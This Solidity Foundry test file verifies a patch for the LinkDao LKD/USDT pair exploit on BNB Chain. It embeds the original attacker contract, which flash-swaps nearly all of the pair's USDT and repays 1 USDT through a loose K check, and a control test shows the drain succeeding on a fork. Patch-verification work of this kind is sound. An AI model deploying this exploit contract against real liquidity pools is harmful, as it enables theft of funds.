// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch test for the LinkDao LKD/USDT pair exploit (BSC, fork block 33,527,744).
//
// The pair 0x6524…B6de is not verified on BscScan; its code is the LinkdaoDexPair contract of the
// verified LinkdaoDexFactory 0x717D…1b7A (source set in patch/verified/, patched file in patch/src/).
// patch/build-runtime.py checks that the verified source reproduces the pair's runtime byte for byte,
// then compiles the patched copy with the same settings and writes the runtime etched here.
//
// The fix scales the right-hand side of the swap's K check by totalFeePercentage² (1e8) instead of
// the hard-coded 1e6 left over from Uniswap V2's 1000-based fee math, and records the reserves after
// the pair pays its fee rebate to msg.sender, so getReserves() matches the balances. Without the
// second change the now-exact K check rejects every reserve-quoted swap that follows a swap with a
// rebate (the reserves would overstate the balance by the rebate).
//
// Run: _shared/run_poc.sh 2023-11-LinkDao_exp -vv

interface IERC20Like {
    function balanceOf(address owner) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
}

interface ILinkdaoPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data)
        external
        returns (uint256, uint256);
    function getReserves() external view returns (uint112, uint112, uint32);
    function sync() external;
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955; // token0
address constant LKD = 0xaF027427DC6d31A3e7e162A710a5Fe27e63E275F; // token1
address constant PAIR = 0x6524a5Fd3FEc179Db3b3C1d21F700Da7aBE6B0de;

string constant PATCHED_RUNTIME = "patch/runtime/0x6524a5fd3fec179db3b3c1d21f700da7abe6b0de.hex";

/// The PoC's attack, unchanged: flash-swap 29,663.35614 USDT out and repay 1 USDT in the callback
/// (selector 0xdc6eaaa9 = LinkdaoDexCall(address,uint256,uint256,bytes), dispatched by fallback()).
contract LinkDaoAttacker {
    function attack() external {
        IERC20Like(USDT).balanceOf(PAIR);
        ILinkdaoPair(PAIR).swap(29_663_356_140_000_000_000_000, 0, address(this), hex"313233");
    }

    function xdc6eaaa9() public {
        IERC20Like(USDT).transfer(PAIR, 1_000_000_000_000_000_000);
    }

    fallback() external payable {
        bytes4 selector = bytes4(msg.data);
        if (selector == 0xdc6eaaa9) {
            return xdc6eaaa9();
        }
        revert("no such function");
    }
}

contract LinkDaoPatchTest is Test {
    LinkDaoAttacker attacker;
    address trader = makeAddr("trader");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 33_527_744);
        attacker = new LinkDaoAttacker{salt: bytes32(uint256(0x11d4))}();
    }

    function _applyPatch() internal {
        vm.etch(PAIR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Honest swap amount for `amountIn` USDT -> LKD with the pair's 0.25% fee (25 / 10000).
    function _quoteUsdtToLkd(uint256 amountIn) internal view returns (uint256) {
        (uint112 r0, uint112 r1,) = ILinkdaoPair(PAIR).getReserves();
        uint256 inWithFee = amountIn * 9975;
        return (inWithFee * r1) / (uint256(r0) * 10000 + inWithFee);
    }

    /// Control: on the original code the flash swap passes the K check and keeps ~99% of the USDT.
    function test_vulnerable_drainsUsdt() public {
        uint256 pairBefore = IERC20Like(USDT).balanceOf(PAIR);
        attacker.attack();
        uint256 pairAfter = IERC20Like(USDT).balanceOf(PAIR);
        uint256 stolen = IERC20Like(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("pair USDT before", pairBefore, 18);
        emit log_named_decimal_uint("pair USDT after ", pairAfter, 18);
        emit log_named_decimal_uint("attacker USDT   ", stolen, 18);
        assertGt(stolen, 29_600 ether, "attacker drained the pair");
        assertLt(pairAfter, pairBefore / 99, "pair kept ~1% of its USDT");
    }

    /// Same attack against the patched pair: the K check now demands the full constant product.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdt = IERC20Like(USDT).balanceOf(PAIR);
        uint256 pairLkd = IERC20Like(LKD).balanceOf(PAIR);
        vm.expectRevert(bytes("LinkdaoDex: K"));
        attacker.attack();
        assertEq(IERC20Like(USDT).balanceOf(PAIR), pairUsdt, "pair keeps its USDT");
        assertEq(IERC20Like(LKD).balanceOf(PAIR), pairLkd, "pair keeps its LKD");
        assertEq(IERC20Like(USDT).balanceOf(address(attacker)), 0, "attacker gets nothing");
        emit log_named_decimal_uint("pair USDT (unchanged)", pairUsdt, 18);
    }

    /// Honest USDT -> LKD swaps quoted from getReserves() (as a router does) at the constant-product
    /// price with the 0.25% fee still go through, twice in a row; each pays the trader the
    /// 40%-of-fee rebate, and the recorded reserves equal the balances afterwards.
    function test_patched_honestSwapsStillWork() public {
        _applyPatch();
        // The fork's reserves already overstate the USDT balance by earlier rebates (29,963 vs
        // 29,962.986); anyone can sync() once to clear what the unpatched code left behind.
        ILinkdaoPair(PAIR).sync();
        uint256 amountIn = 1_000 ether;
        deal(USDT, trader, 2 * amountIn);

        for (uint256 i; i < 2; ++i) {
            uint256 out = _quoteUsdtToLkd(amountIn);
            (uint112 r0, uint112 r1,) = ILinkdaoPair(PAIR).getReserves();
            uint256 lkdBefore = IERC20Like(LKD).balanceOf(trader);
            uint256 usdtBefore = IERC20Like(USDT).balanceOf(trader);

            vm.startPrank(trader);
            IERC20Like(USDT).transfer(PAIR, amountIn);
            ILinkdaoPair(PAIR).swap(0, out, trader, "");
            vm.stopPrank();

            (uint112 n0, uint112 n1,) = ILinkdaoPair(PAIR).getReserves();
            assertEq(IERC20Like(LKD).balanceOf(trader) - lkdBefore, out, "trader received the quoted LKD");
            // rebate: 1000 USDT * 25 / 10000 * 4000 / 10000 = 1 USDT
            assertEq(IERC20Like(USDT).balanceOf(trader), usdtBefore - amountIn + 1 ether, "fee rebate paid");
            assertEq(n0, IERC20Like(USDT).balanceOf(PAIR), "reserve0 == USDT balance");
            assertEq(n1, IERC20Like(LKD).balanceOf(PAIR), "reserve1 == LKD balance");
            assertGe(uint256(n0) * n1, uint256(r0) * r1, "k does not decrease");
            emit log_named_decimal_uint("LKD out for 1000 USDT", out, 18);
        }
    }

    /// The check is now tight: asking for 0.1% more than the fair amount reverts with K
    /// (on the original code the 100x-loose check would let it through).
    function test_patched_overdrawReverts() public {
        _applyPatch();
        ILinkdaoPair(PAIR).sync();
        uint256 amountIn = 1_000 ether;
        deal(USDT, trader, amountIn);
        uint256 out = _quoteUsdtToLkd(amountIn);

        vm.startPrank(trader);
        IERC20Like(USDT).transfer(PAIR, amountIn);
        vm.expectRevert(bytes("LinkdaoDex: K"));
        ILinkdaoPair(PAIR).swap(0, out + out / 1000, trader, "");
        vm.stopPrank();
    }
}
